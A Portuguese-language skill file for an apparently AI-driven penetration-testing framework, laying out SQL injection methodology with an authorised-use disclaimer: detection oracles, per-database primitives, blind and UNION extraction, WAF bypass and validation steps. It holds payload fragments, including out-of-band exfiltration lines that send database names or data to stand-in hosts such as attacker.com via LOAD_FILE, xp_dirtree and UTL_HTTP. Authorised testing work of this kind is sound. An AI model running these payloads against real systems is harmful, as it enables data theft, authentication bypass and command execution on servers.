---
name: sql-injection
description: Injecao SQL moderna - UNION, cega booleana/temporal, baseada em erro, out-of-band e bordas de ORM/query-builder - com extracao por oraculo discreto e validacao na fronteira exata da construcao da query
license: Apache-2.0
metadata:
  author: anubis
  category: exploit
---

# SQL Injection

> Uso autorizado apenas. Nada aqui se aplica fora do escopo/RoE carregado em
> ``anubis.guard``. Alvo fora de escopo = pare.

## Quando usar
Onde quer que input do usuario seja concatenado em SQL. A exploracao atual mora menos no `' OR 1=1` classico e mais nas diferencas de parser, nas bordas de ORM e query-builder, em superficies JSON/JSONB/CTE e em canais cegos e out-of-band. Trate toda concatenacao de string em SQL como suspeita ate prova de parametrizacao.

## Pré-requisitos / escopo
- Engajamento com escopo e autorizacao validos (``anubis.guard.scope``); o alvo
  precisa estar in-scope antes de qualquer comando.
- Sandbox ativo; proxy de evidencia de pe quando houver trafego HTTP.
- Perfil de ruido e budget definidos (``quiet``/``balanced``/``aggressive``).

## Procedimento
Fluxo: identifique a forma da query, decida se o input cai em identificador ou valor, confirme a classe de injecao pelo oraculo mais discreto disponivel, estabeleca um canal de extracao e so entao pivote para metadata e tabelas de alto valor. SQLi vence onde autorizacao e construcao de query se afastam das suposicoes do desenvolvedor.

### Superficie

Bancos relacionais classicos (MySQL/MariaDB, PostgreSQL, MSSQL, Oracle) e as superficies mais novas: operadores JSON/JSONB, full-text, geoespacial, window function, CTE e lateral join. Caminhos de integracao: ORM, query builder, stored procedure, servidor de busca, exporters de relatorio. Input chega por path/query/body/header/cookie em encodings mistos (URL, JSON, XML, multipart). Distinga identificador (nome de tabela/coluna, exige quoting) de valor (literal, exige aspas/CAST). Pontos de atrito frequentes: `whereRaw`/`orderByRaw`, template de string em ORM, coercao de JSON, operador de containment de array, endpoint batch e gerador de relatorio que embute filtro direto.

### Canais de deteccao

- **Erro:** provoque erro de tipo, constraint ou parser que revela stack, versao ou caminho.
- **Booleano:** pareie requests que diferem so na verdade do predicado e compare status/body/length/ETag.
- **Tempo:** `SLEEP`/`pg_sleep`/`WAITFOR`, sempre com gating por subselect para nao sofrer do jitter global.
- **Out-of-band:** callback DNS/HTTP via primitiva do DBMS, o mais discreto e o que contorna caminho de resposta estrito.

### Primitivas por DBMS

**MySQL:** `@@version`, `database()`, `user()`; erro via `extractvalue()`/`updatexml()` e funcoes JSON; `LOAD_FILE()` e `INTO DUMPFILE/OUTFILE` (exige FILE e `secure_file_priv`); OOB por `LOAD_FILE(CONCAT('\\\\',database(),'.attacker.com\\a'))`; tempo com `SLEEP(n)`/`BENCHMARK`.

**PostgreSQL:** `version()`, `current_user`, `current_database()`; erro por cast invalido ou divisao por zero, e `xpath()` do xml2; OOB por `COPY (program ...)`, dblink/FDW ou extensao http; `pg_sleep(n)`; arquivo via `COPY` (superuser), `lo_import`/`lo_export`; JSONB com `->`, `->>`, `@>`, `?|` e lateral/CTE para extracao cega.

**MSSQL:** `@@version`, `db_name()`, `system_user`; OOB por `xp_dirtree`/`xp_fileexist` e HTTP via `sp_OACreate` se habilitado; exec por `xp_cmdshell` (quase sempre off) e `OPENROWSET`; `WAITFOR DELAY '0:0:5'`; erro por convert/parse e vazamento via `FOR XML PATH`.

**Oracle:** banner de `v$version`, `ora_database_name`, `user`; OOB por `UTL_HTTP`/`DBMS_LDAP`/`UTL_INADDR`/`HTTPURITYPE`; `dbms_lock.sleep(n)`; erro por `to_number`/`to_date` e `XMLType`; arquivo por `UTL_FILE` com objeto de diretorio.

### Classes de bug

**UNION.** Determine contagem e tipo de coluna com `ORDER BY n` e `UNION SELECT null,...`, alinhe tipos com `CAST`/`CONVERT` forcando para text/json no render. Se UNION e filtrado, caia em erro ou cego.

**Cega.** Ramifique em predicado de 1 bit com `SUBSTRING`/`ASCII`, `LEFT`/`RIGHT` ou operador JSON/array; use busca binaria no espaco de caracteres para economizar request; codifique a saida (hex/base64) para normalizar; condicione o delay dentro de subquery: `AND (SELECT CASE WHEN (predicate) THEN pg_sleep(0.5) ELSE 0 END)`.

**Out-of-band.** `xp_dirtree \\\\<data>.attacker.tld\\a` (MSSQL), `UTL_HTTP.REQUEST('http://<data>.attacker')` (Oracle), `LOAD_FILE` com caminho UNC (MySQL). Embute dado em label DNS ou query HTTP.

**Escrita.** Bypass de auth por tautologia OR ou subselect na checagem de login; mudanca de role/plan/flag quando UPDATE e injetavel; file write por `INTO OUTFILE`/`COPY TO`/`xp_cmdshell`; abuso de job/proc quando a permissao deixa.

**ORM e query builder.** APIs perigosas (`whereRaw`/`orderByRaw`, interpolacao em LIKE/IN/ORDER), injecao por quoting de identificador, operador de containment JSON exposto com fragmento cru, e parametrizacao parcial que deixa operador ou lista `IN (...)` sem bind.

**Contextos incomuns.** `CASE WHEN` em ORDER BY/GROUP BY/HAVING como canal booleano; injecao no OFFSET para timing ou formato de pagina; helpers de full-text (`MATCH AGAINST`, `to_tsquery`); geracao de erro via documento XML/JSON malformado.

### Bypass

Whitespace com `/**/`, comentario, quebra de linha, tab e espaco ideografico (`0xe3 0x80 0x80`); divisao de palavra-chave (`UN/**/ION`, `U%4eION`, case folding); truque numerico (notacao cientifica, hex `0x61646d696e`); encoding (URL duplo, Unicode NFKC/NFD misto, `char()`/`CONCAT_ws`); e relocacao de clausula via subselect, derived table, CTE (`WITH`) ou lateral join para esconder o formato.

### Validacao

1. Oraculo confiavel (erro/booleano/tempo/OAST) com controle provado alternando o predicado.
2. Metadata verificavel extraida (versao, usuario atual, nome do banco) pelo canal estabelecido.
3. Alvo nao trivial recuperado ou modificado (linha de tabela, flag de role) dentro do escopo.
4. Requests reproduziveis que diferem so no fragmento injetado.
5. Quando cabe, bypass de defesa em profundidade (WAF ligado, ainda explotavel por variante).

Na pratica: escolha primeiro o oraculo discreto e evite sleep longo; normalize a resposta (length/ETag/digest) para reduzir variancia; trate ORM como wrapper fino e audite `whereRaw`/`orderByRaw`; use CTE/derived table para contrabandear expressao quando o filtro bloqueia SELECT direto; e explore operador JSON/JSONB do Postgres e funcoes JSON do MySQL como side channel.

### Falsos positivos

- Erro generico sem relacao com parsing SQL ou constraint.
- Tamanho de resposta estatico por templating, nao pela verdade do predicado.
- Delay de rede/CPU sem relacao com a funcao injetada.
- Query parametrizada sem concatenacao, confirmada por code review.

### Impacto

Exfiltracao direta de dado e exposicao regulatoria, bypass de autenticacao/autorizacao por predicado manipulado, acesso a arquivo ou execucao de comando no servidor conforme plataforma e privilegio, e impacto persistente em supply chain via dado, job ou procedure modificados.

## Evidência a capturar
- Requisicao e resposta HTTP verbatim (par request/response do proxy),
- PoC minimo executavel e os passos exatos de reproducao,
- Resultado observado que prova o impacto (dado vazado, execucao, bypass).

## Saída esperada
Findings verificados (status ``verified``/``reproducible``) com severidade, CVSS, classificacao OWASP e evidencia vinculada.
